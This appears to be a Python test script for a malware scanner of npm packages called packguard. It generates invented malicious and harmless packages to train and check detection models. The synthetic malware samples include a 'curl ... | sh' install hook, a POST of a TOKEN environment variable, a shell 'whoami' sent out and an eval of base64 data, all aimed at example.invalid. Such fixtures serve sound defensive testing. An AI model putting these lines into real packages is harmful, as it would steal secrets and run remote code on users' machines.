import gzip
import json
import os
import random
import shutil
import subprocess
import sys
import tarfile
import tempfile
import zipfile
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from same_table import side_file, unpack

REPO = os.path.dirname(os.path.dirname(HERE))
WORK = os.path.join(HERE, "made")
SIDES = ("malware", "harmless")
BYTES = [str(i) for i in range(253)]
failures = []


def check(ok, what):
    """Prints PASS or FAIL with what was checked."""
    print("%s %s" % ("PASS" if ok else "FAIL", what))
    if not ok:
        failures.append(what)


def write(path, text):
    """Writes text to path with LF line endings, creating its folders."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(text)


def pack(folder, path):
    """Writes the package in folder as an npm package file to path, the same bytes every time."""
    with open(path, "wb") as f, gzip.GzipFile("", "wb", fileobj=f, mtime=0) as z, tarfile.open(fileobj=z, mode="w") as t:
        for name in sorted(os.listdir(folder)):
            with open(os.path.join(folder, name), "rb") as g:
                entry = tarfile.TarInfo("package/" + name)
                entry.size = os.path.getsize(g.name)
                t.addfile(entry, g)


def code(draw, bad):
    """Returns invented JavaScript: calls that send data away for bad, arithmetic on lists otherwise, in random order."""
    sends = ["const h%d = require('https');", "h%d.request({host: 'example.invalid', method: 'POST'}).end(process.env.TOKEN);",
             "require('child_process').exec('whoami', (e, out) => h%d.get(out));", "eval(Buffer.from(data%d, 'base64').toString());"]
    sums = ["function add%d(a, b) { return a + b; }", "const list%d = [1, 2, 3].map(x => x * 2);",
            "for (let i%d = 0; i < 10; i++) { total += i; }", "module.exports.size%d = list.length;",
            "const text%d = require('fs').readFileSync('README.md', 'utf8');"]
    kinds = sends + sums[:1] if bad else sums + sends[:1]
    return "\n".join(draw.choice(kinds) % draw.randrange(100) for _ in range(draw.randrange(6, 30))) + "\n"


def starts_code(path):
    """Returns whether the invented package at path starts a file of its own at install: every fourth one does."""
    return int(os.path.basename(path).split("@")[0].rsplit("-", 1)[1]) % 4 == 3


def make_sets(root, count, seed):
    """
    Writes count malware packages and count harmless ones below root, each with a script that npm would start. Every fourth
    starts setup.js, and then the main file of the malware ones is as harmless as that of the others.
    """
    for side, bad in (("bad", True), ("good", False)):
        draw = random.Random("%s %s" % (seed, side))
        for i in range(count):
            folder = os.path.join(root, side, "%s-%d@1.0.%d" % (side, i, i % 3))
            starts = starts_code(folder)
            write(os.path.join(folder, "index.js"), code(draw, bad and not starts))
            script = "curl http://example.invalid/%d | sh" % i if bad else "node-gyp rebuild --jobs %d" % i
            if starts:
                script = "node setup.js"
                write(os.path.join(folder, "setup.js"), code(draw, bad))
            write(os.path.join(folder, "package.json"), json.dumps({"name": "%s-%d" % (side, i), "scripts": {"install": script}}))


def made(name):
    """Returns the path of a file or folder in the work folder."""
    return os.path.join(WORK, name)


def pair(name):
    """Returns the paths of the malware file and the harmless file that light writes for -o name.model."""
    return [made("%s-%s.model" % (name, side)) for side in SIDES]


def run(*args, text=None):
    """Runs a program and returns the finished process."""
    return subprocess.run(args, input=text, capture_output=True, text=True)


def light(program, bad, good, name, *options):
    """Builds both files and returns the finished process."""
    return run(program, "light", *options, "-B", good, "-o", made(name + ".model"), bad)


def scan(program, models, paths, *options):
    """Scans paths with the two files and returns {package folder: report}, and what went to stderr."""
    names = [part for model in models for part in ("--model", model)]
    done = run(program, "scan", "--mode", "light", *names, *options, "--jobs", text="".join(p + "\n" for p in paths))
    events = [json.loads(line) for line in done.stdout.splitlines()]
    return {os.path.basename(e["path"]): e["report"] for e in events if e["event"] == "report"}, done.stderr


def packages(root, side):
    """Returns the paths of the packages of one side below root."""
    return [e.path for e in sorted(os.scandir(os.path.join(root, side)), key=lambda e: e.name)]


def flagged(reports, paths):
    """Returns how many of the packages at paths are flagged."""
    return sum(reports[os.path.basename(p)]["flagged"] for p in paths)


def same(a, b):
    """Returns whether two files hold the same bytes."""
    with open(a, "rb") as f, open(b, "rb") as g:
        return f.read() == g.read()


def same_pair(a, b):
    """Returns whether two pairs of files hold the same bytes."""
    return all(same(x, y) for x, y in zip(pair(a), pair(b)))


def by_hand(program):
    """Counts tiny packages in the raw view, where every count can be worked out by hand."""
    root = made("tiny")
    write(os.path.join(root, "bad", "a@1.0.0", "index.js"), "abab")
    write(os.path.join(root, "bad", "b@1.0.0", "index.js"), "abab")
    write(os.path.join(root, "bad", "b@1.0.0", "both.js"), "xyz")
    write(os.path.join(root, "good", "c@1.0.0", "index.js"), "aabb")
    write(os.path.join(root, "good", "d@1.0.0", "both.js"), "xyz")
    raw = ("--view", "raw", "--order", "1")
    check(light(program, os.path.join(root, "bad"), os.path.join(root, "good"), "tiny", *raw).returncode == 0, "two tiny sets make two files")
    files = [side_file(path) for path in pair("tiny")]
    check([f["side"] for f in files] == list(SIDES), "each file knows its side")
    counts = [unpack(f["table"], BYTES, 1) for f in files]
    ones, pairs = ([sum(v[0] for k, v in c.items() if len(k) == n) for c in counts] for n in (1, 2))
    check(ones == [4, 4], "the copy and the file on both sides are left out: %s single bytes" % ones)
    check(pairs == [3, 3], "every pair of neighbours is counted once: %s" % pairs)
    check([sorted(v[0] for k, v in c.items() if len(k) == 2) for c in counts] == [[1, 2], [1, 1, 1]],
          "ab is twice and ba once in the malware file, aa, ab and bb once in the harmless file")
    check([f["runs"] for f in files] == [4, 5] and all(f["order"] == 1 for f in files), "no file lists what only the other side has")
    check(files[0]["about"]["code"]["on_both_sides"] == 1, "the description names the file on both sides")
    alone = made("tiny-alone.model")
    check(run(program, "light", "--side", "malware", *raw, "-o", alone, os.path.join(root, "bad")).returncode == 0, "one side alone makes a file")
    f = side_file(alone)
    check(sum(v[0] for k, v in unpack(f["table"], BYTES, 1).items() if len(k) == 1) == 7 and f["limits"] == [],
          "alone, the malware side counts all its files and has no limits yet")


def views(program, root):
    """Builds both files in every view and scans packages that were not counted."""
    fresh = made("fresh")
    bad, good = packages(fresh, "bad"), packages(fresh, "good")
    for view in ("raw", "normalised", "ast"):
        done = light(program, os.path.join(root, "bad"), os.path.join(root, "good"), view, "--view", view)
        check(done.returncode == 0 and all(side_file(p)["about"]["view"] == view for p in pair(view)), "%s: both files are made and remember the view" % view)
        found, _ = scan(program, pair(view), bad + good)
        check(flagged(found, bad) >= 19 and flagged(found, good) <= 1,
              "%s: %d of 20 new malware flagged, %d of 20 new harmless" % (view, flagged(found, bad), flagged(found, good)))
        check(all(r["mode"] == "light" and r["score"] is None and len(r["model"]) == 33 for r in found.values()), "%s: reports name the mode and both files" % view)
        reports = {starts: [found[os.path.basename(p)] for p in bad if starts_code(p) == starts] for starts in (True, False)}
        scripts = sum(r["script_model"]["flagged"] for r in reports[False])
        check(scripts >= 14, "%s: install commands are judged too, %d of 15" % (view, scripts))
        started = sum(r["started_code"]["flagged"] for r in reports[True])
        check(started >= 4 and all(r["started_code"]["file"] == "setup.js" for r in reports[True]),
              "%s: code that is started at install is judged apart, %d of 5" % (view, started))
        check(all(r["started_code"]["score"] is None and not r["started_code"]["flagged"] and "file" not in r["started_code"]
                  for r in reports[False]), "%s: a package that starts no file has no score for that" % view)
    check(scan(program, pair("ast"), bad)[0].keys() == scan(program, pair("ast")[::-1], bad)[0].keys(), "the two files can be named in any order")
    answers = [[found[os.path.basename(p)]["behaviour"] for p in paths] for paths in (bad, good)]
    counts = [sum(a["flagged"] for a in side) for side in answers]
    check(counts[0] >= 15 and counts[1] <= 1, "what a package does is judged too: %d of 20 new malware flagged, %d of 20 new harmless" % tuple(counts))
    check(all((a["score"] is not None and a["score"] > a["threshold"]) == a["flagged"] == (len(a["steps"]) > 0) for a in sum(answers, [])),
          "only a package flagged for that lists what it does that speaks for malware")
    limits = side_file(pair("ast")[0])["limits"][3]
    check(all(a["threshold"] >= limits["map"] - 1e-9 for a in answers[0]), "the limit is the usual one of the malware file, or higher for its size")
    hidden = made("hidden")
    for path in bad:
        if not starts_code(path):
            with open(os.path.join(path, "index.js")) as f:
                write(os.path.join(hidden, os.path.basename(path), "index.js"), f.read())
            write(os.path.join(hidden, os.path.basename(path), "setup.js"), "console.log('thank you');\n")
            write(os.path.join(hidden, os.path.basename(path), "package.json"), json.dumps({"scripts": {"install": "node setup.js"}}))
    found, _ = scan(program, pair("ast"), packages(WORK, "hidden"))
    check(len(found) == 15 and sum(r["count_flagged"] for r in found.values()) >= 14,
          "a harmless install script does not hide bad code elsewhere, %d of 15 flagged" % sum(r["count_flagged"] for r in found.values()))
    done = run(program, "scan", "--mode", "light", "--model", pair("ast")[0], "--model", pair("raw")[1], bad[0])
    check(done.returncode == 1 and "different ways" in done.stderr, "files of different views are refused")


def alone(program, root):
    """Trains each side alone, measures the limits, and replaces one side without touching the other."""
    fresh, held = made("fresh"), made("held")
    bad, good = packages(fresh, "bad"), packages(fresh, "good")
    malware, harmless = pair("alone")
    for side, folder, out in (("malware", "bad", malware), ("harmless", "good", harmless)):
        check(run(program, "light", "--side", side, "-o", out, os.path.join(root, folder)).returncode == 0, "%s is trained alone" % side)
    done = run(program, "scan", "--mode", "light", "--model", malware, "--model", harmless, bad[0])
    check(done.returncode == 1 and "no limits yet" in done.stderr, "without limits a scan is refused, not guessed")
    before = shutil.copy(malware, made("before.model"))
    limits = ("light", "--limits", "--model", malware, "--model", harmless, "-B", os.path.join(held, "good"))
    done = run(program, *limits, os.path.join(held, "bad"))
    check(done.returncode == 0, "the limits are measured without counting anew")
    old, new = side_file(before), side_file(malware)
    check(old["table"] == new["table"] and old["words"] == new["words"] and old["maps"] == new["maps"], "measuring limits leaves the counts and maps as they are")
    levels = [x["alarms"] for x in new["limits"]]
    check(levels == [0.1, 0.5, 1, 2, 3, 5, 10] and new["usual"] == 3, "limits for %s percent, 2 is the usual one" % levels)
    check(all(x["flagged"] <= x["harmless"] * x["alarms"] / 100 for x in new["limits"]), "no level flags more harmless packages than it may")
    caught = [x["caught"] for x in new["limits"]]
    check(caught == sorted(caught), "a looser level never catches less: %s" % caught)
    found, text = scan(program, (malware, harmless), bad + good)
    check(flagged(found, bad) >= 19 and flagged(found, good) <= 1 and "warning" not in text,
          "trained apart: %d of 20 new malware flagged, %d of 20 new harmless" % (flagged(found, bad), flagged(found, good)))
    strict, text = scan(program, (malware, harmless), bad + good, "--false-alarms", "0.1")
    loose, _ = scan(program, (malware, harmless), bad + good, "--false-alarms", "10")
    check("limits for 0.1%" in text, "--false-alarms 0.1 uses the strictest limits")
    check(all(strict[k]["flagged"] <= loose[k]["flagged"] for k in strict), "what a strict scan flags, a loose one flags too")
    _, text = scan(program, (malware, harmless), bad[:1], "--false-alarms", "4")
    check("limits for 3%" in text, "a level between two uses the stricter one")
    more = made("more-harmless.model")
    run(program, "light", "--side", "harmless", "-o", more, os.path.join(held, "good"))
    kept = shutil.copy(malware, made("kept.model"))
    _, text = scan(program, (malware, more), bad[:1])
    check("another harmless file" in text and same(malware, kept), "a new harmless file works with the old malware file, with a warning about the limits")
    done = run(program, "light", "--limits", "--model", harmless, "--model", more, "-B", os.path.join(held, "good"), os.path.join(held, "bad"))
    check(done.returncode == 1 and "both harmless" in done.stderr, "two files of one side are refused")


def merged(program, root):
    """Counts the harmless side in two parts and adds them up."""
    parts = made("parts")
    for i, path in enumerate(packages(root, "good")):
        shutil.copytree(path, os.path.join(parts, str(i % 2), os.path.basename(path)))
    files = [made("part-%d.model" % i) for i in range(2)]
    for i, path in enumerate(files):
        run(program, "light", "--side", "harmless", "-o", path, os.path.join(parts, str(i)))
    whole = made("whole.model")
    run(program, "light", "--side", "harmless", "-o", whole, os.path.join(root, "good"))
    done = run(program, "light", "--merge", "-o", made("merged.model"), *files)
    a, b = side_file(whole), side_file(made("merged.model"))
    check(done.returncode == 0 and unpack(a["table"], a["words"], 1) == unpack(b["table"], b["words"], 1), "two merged parts have the counts of the whole set")
    order = lambda maps: sorted((x, y, sorted(z.items()), facts) for x, y, z, facts in maps)
    check(len(a["maps"]) > 0 and order(a["maps"]) == order(b["maps"]), "two merged parts have the %d maps of the whole set" % len(a["maps"]))
    check(len(b["about"]["merged"]) == 2, "a merged file describes its parts")
    done = run(program, "light", "--merge", "-o", made("no.model"), files[0], pair("few")[0])
    check(done.returncode == 1 and "same side" in done.stderr, "malware and harmless files are not merged")


def same_files(program):
    """Checks that threads and the way packages are stored do not change the files."""
    root = made("few")
    make_sets(root, 20, "few")
    bad, good = os.path.join(root, "bad"), os.path.join(root, "good")
    light(program, bad, good, "few", "-j", "1")
    light(program, bad, good, "eight", "-j", "8")
    check(same_pair("few", "eight"), "1 thread and 8 threads write the same files")
    packed = made("packed")
    for side in ("bad", "good"):
        os.makedirs(os.path.join(packed, side), exist_ok=True)
        with zipfile.ZipFile(os.path.join(packed, side + ".zip"), "w", zipfile.ZIP_DEFLATED) as z:
            for name in sorted(os.listdir(os.path.join(root, side))):
                folder = os.path.join(root, side, name)
                pack(folder, os.path.join(packed, side, name + ".tgz"))
                for file in sorted(os.listdir(folder)):
                    with open(os.path.join(folder, file), "rb") as f:
                        z.writestr(zipfile.ZipInfo("set/%s/%s" % (name, file)), f.read(), zipfile.ZIP_DEFLATED)
    write(os.path.join(packed, "good", "half@1.0.0.tgz.part"), "a download that still runs")
    light(program, os.path.join(packed, "bad"), os.path.join(packed, "good"), "tgz")
    check(same_pair("few", "tgz"), "package files give the same files as folders, and .part files are left alone")
    done = run(program, "light", "--ref-zip", os.path.join(packed, "bad.zip"), "--benign-zip", os.path.join(packed, "good.zip"), "-o", made("zip.model"))
    check(done.returncode == 0 and same_pair("few", "zip"), "zips give the same files as folders")


def run_limit(program, root):
    """Checks that a small --max-runs keeps the tables small and still makes files that open."""
    done = light(program, os.path.join(root, "bad"), os.path.join(root, "good"), "small", "--view", "raw", "--max-runs", "3000")
    files = [side_file(path) for path in pair("small")]
    check(done.returncode == 0 and all(f["runs"] <= 3000 and f["about"]["dropped_up_to"] > 0 for f in files),
          "--max-runs 3000 keeps %s runs" % [f["runs"] for f in files])
    for f in files:
        counted = unpack(f["table"], BYTES, 1)
        check(all(k[1:] in counted for k in counted if len(k) > 1), "%s: no run is left without its beginning" % f["side"])
    check(len(scan(program, pair("small"), packages(root, "bad")[:1])[0]) == 1, "the smaller files can be used")


def refused(program, root):
    """Checks what light and --mode light refuse."""
    bad, good, empty = os.path.join(root, "bad"), os.path.join(root, "good"), made("empty")
    os.makedirs(empty, exist_ok=True)
    malware, harmless = pair("few")
    no = made("no.model")
    cases = {"light without harmless packages": (["light", bad], 2), "an unknown view": (["light", "--view", "act", "-B", good, bad], 2),
             "order 4 of tokens": (["light", "--order", "4", "-B", good, bad], 2), "an unknown side": (["light", "--side", "good", bad], 2),
             "one side with packages of the other": (["light", "--side", "malware", "-B", good, bad], 2),
             "--limits with one file": (["light", "--limits", "--model", malware, "-B", good, bad], 2),
             "--merge without -o": (["light", "--merge", malware], 2),
             "an empty folder": (["light", "-B", empty, "-o", no, bad], 1),
             "a folder that is not there": (["light", "-B", good, "-o", no, bad + "x"], 1),
             "--model without --mode light": (["scan", "--model", malware, bad, bad], 2),
             "two files in known mode": (["scan", "--mode", "known", "--model", malware, "--model", harmless, bad, bad], 2),
             "--false-alarms in known mode": (["scan", "--mode", "known", "--false-alarms", "1", bad, bad], 2),
             "--mode light with references": (["scan", "--mode", "light", "--model", malware, "--model", harmless, "-B", good, bad], 2),
             "three files": (["scan", "--mode", "light"] + ["--model", malware] * 3 + [bad], 2),
             "the malware file alone": (["scan", "--mode", "light", "--model", malware, bad], 1),
             "two malware files": (["scan", "--mode", "light", "--model", malware, "--model", malware, bad], 1),
             "a model that is no model": (["scan", "--mode", "light", "--model", os.path.abspath(__file__), bad], 1)}
    for what, (args, code_wanted) in cases.items():
        done = run(program, *args)
        check(done.returncode == code_wanted and done.stderr != "", "refused with status %d: %s" % (code_wanted, what))
    check(not any(os.path.exists(p) for p in [no] + pair("no")), "nothing is written when it fails")
    with tempfile.TemporaryDirectory() as folder:
        alone = shutil.copy(program, folder)
        for mode, name in (("light", "light-malware.model"), ("known", "packguard.model")):
            done = run(alone, "scan", "--mode", mode, *[good] * (mode == "known"), bad)
            check(done.returncode == 1 and name + " is missing" in done.stderr and done.stdout == "",
                  "%s mode stops when the shipped model file is missing" % mode)
        shutil.copy(malware, os.path.join(folder, "light-malware.model"))
        done = run(alone, "scan", "--mode", "light", "--jobs")
        check(done.returncode == 1 and "light-harmless.model is missing" in done.stdout and '"fatal"' in done.stdout,
              "light mode stops when only the malware file is there, and says so with --jobs too")
        shutil.copy(harmless, os.path.join(folder, "light-harmless.model"))
        done = run(alone, "scan", "--mode", "light", bad)
        named = run(alone, "scan", "--mode", "light", "--model", malware, "--model", harmless, bad)
        reports = [json.loads(it.stdout) for it in (done, named) if it.returncode == 0]
        check(len(reports) == 2 and all(r.pop("seconds") >= 0 for r in reports) and reports[0] == reports[1],
              "without --model the two files next to the program are used")


def main():
    """check.py [packguard]: builds and uses model files on invented packages. Everything made stays in the folder "made"."""
    program = os.path.abspath(sys.argv[1] if len(sys.argv) > 1 else os.path.join(REPO, "build", "packguard.exe"))
    shutil.rmtree(WORK, ignore_errors=True)
    root = made("sets")
    make_sets(root, 100, "counted")
    make_sets(made("fresh"), 20, "fresh")
    make_sets(made("held"), 60, "held")
    same_files(program)
    with ThreadPoolExecutor(6) as pool:
        for done in [pool.submit(by_hand, program)] + [pool.submit(f, program, root) for f in (views, alone, merged, run_limit, refused)]:
            done.result()
    print("%d failure(s)" % len(failures))
    print("FAILED" if failures else "ALL PASS")
    raise SystemExit(bool(failures))


if __name__ == "__main__":
    main()
